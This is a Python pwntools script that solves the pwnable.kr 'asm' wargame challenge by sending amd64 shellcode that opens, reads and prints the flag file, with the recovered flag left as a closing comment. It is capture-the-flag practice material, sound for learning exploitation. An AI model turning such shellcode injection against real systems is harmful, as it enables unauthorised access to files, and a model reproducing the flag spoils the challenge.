import argparse
import sys, os
sys.path.append(os.environ.get('PWNFAST_PATH'))
from pwn import *
from pwnfast import *

_p = argparse.ArgumentParser()
_p.add_argument('-d', action="store_true")
_p.add_argument('-r', action="store_true")
_p.add_argument('-s', action="store_true")
args = _p.parse_args()

PROG = './asm'
host, port = 'pwnable.kr', 2222

context.terminal = ['tmux', 'new-window']

gdbscript = 'b *main+323\nc'

def start():
    if args.r:
        return PwnRemote(PROG, host, port)
    elif args.s:
        return PwnSsh(['nc', '0', '9026'], 'asm', host, port, 'guest')
    else:
        return PwnLocal(PROG, args.d, gdbscript=gdbscript, pie_base=0x555555400000)


### ------------------ EXPLOIT ------------------ ###

context.arch = 'amd64'

r = start()

# Stub is just xor'ing all registers to clear them
flag_file = b"this_is_pwnable.kr_flag_file_please_read_this_file.sorry_the_file_name_is_very_loooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooo0000000000000000000000000ooooooooooooooooooooooo000000000000o0o0o0o0o0o0ong"

sh = shellcraft.amd64.open(flag_file, constants.O_RDONLY)
sh += shellcraft.amd64.read('rax', 0x41414e00, 0x40)
sh += shellcraft.amd64.write('1', 0x41414e00, 0x40)

r.sla(b'shellcode: ', asm(sh))

r.interactive()
# Mak1ng_5helLcodE_i5_veRy_eaSy
